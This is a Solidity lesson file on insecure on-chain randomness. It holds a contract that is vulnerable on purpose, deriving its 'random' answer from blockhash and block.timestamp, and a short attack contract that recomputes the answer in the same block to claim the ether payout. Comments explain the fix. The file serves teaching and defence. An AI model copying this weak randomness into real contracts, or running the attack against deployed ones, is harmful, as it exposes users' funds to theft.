// SPDX-License-Identifier: MIT
pragma solidity ^0.8.28;

/**
 * @title Lesson 06 - Insecure Source of Randomness
 * @notice Adapted from Solidity by Example (https://solidity-by-example.org/hacks/randomness/), MIT.
 *
 * WARNING: GuessTheRandomNumber is INTENTIONALLY VULNERABLE. Do not deploy it.
 *
 * THE BUG
 *   blockhash, block.timestamp, block.prevrandao, msg.sender ... are all known
 *   to (or chosen by) other code in the SAME block. They are not random.
 *
 * THE ATTACK
 *   A contract computes the exact same "random" answer in the same transaction
 *   and submits it.
 *
 * THE FIX
 *   Use a verifiable randomness source such as Chainlink VRF, or a
 *   commit-reveal scheme where the value is fixed before it can be seen.
 */
contract GuessTheRandomNumber {
    constructor() payable {}

    function guess(uint256 _guess) public {
        uint256 answer = uint256(keccak256(abi.encodePacked(blockhash(block.number - 1), block.timestamp)));

        if (_guess == answer) {
            (bool sent,) = msg.sender.call{value: 1 ether}("");
            require(sent, "Failed to send Ether");
        }
    }
}

contract RandomnessAttack {
    receive() external payable {}

    function attack(GuessTheRandomNumber target) public {
        // Same inputs, same block -> same answer
        uint256 answer = uint256(keccak256(abi.encodePacked(blockhash(block.number - 1), block.timestamp)));
        target.guess(answer);
    }
}
